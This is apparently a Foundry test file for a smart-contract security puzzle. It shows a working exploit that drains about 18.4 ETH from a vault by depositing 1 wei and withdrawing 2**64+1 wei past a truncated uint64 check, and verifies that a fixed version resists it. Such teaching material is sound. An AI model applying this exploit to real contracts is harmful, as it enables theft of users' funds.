// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;
import {PackedVault} from "../src/PackedVault.sol";
import {PackedVaultFixed} from "../src/PackedVaultFixed.sol";
interface Vm { function prank(address) external; function deal(address, uint256) external; function addr(uint256) external returns (address); function sign(uint256, bytes32) external returns (uint8, bytes32, bytes32); }
Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
interface IV { function deposit() external payable; function withdraw(uint256) external; }
contract Puzzle015Test {
    address thief = address(0xBAD);
    function _deploy(bool f) internal returns (IV v) { v = f ? IV(address(new PackedVaultFixed())) : IV(address(new PackedVault())); for (uint i; i < 3; i++) { address u = address(uint160(0x100 + i)); vm.deal(u, 10 ether); vm.prank(u); v.deposit{value: 10 ether}(); } }
    // deposit 1 wei, then withdraw 2**64 + 1 wei: the truncated check sees "1"
    function _exploit(IV v) internal { vm.deal(thief, 1); vm.prank(thief); v.deposit{value: 1}(); vm.prank(thief); v.withdraw(uint256(type(uint64).max) + 2); }
    function test_exploitWorksOnVulnerable() public { IV v = _deploy(false); _exploit(v); require(thief.balance > 18 ether, "withdrew ~18.4 ETH for 1 wei"); }
    function test_exploitFailsOnFixed() public { IV v = _deploy(true); try this.exploitExt(v) {} catch {} require(thief.balance <= 1 && address(v).balance >= 30 ether, "safe"); }
    function exploitExt(IV v) external { _exploit(v); }
    function _normal(IV v) internal { address u = address(0xB0B); vm.deal(u, 2 ether); vm.prank(u); v.deposit{value: 2 ether}(); vm.prank(u); v.withdraw(1.5 ether); require(u.balance == 1.5 ether, "ok"); }
    function test_normalUseVulnerable() public { _normal(_deploy(false)); }
    function test_normalUseFixed() public { _normal(_deploy(true)); }
}
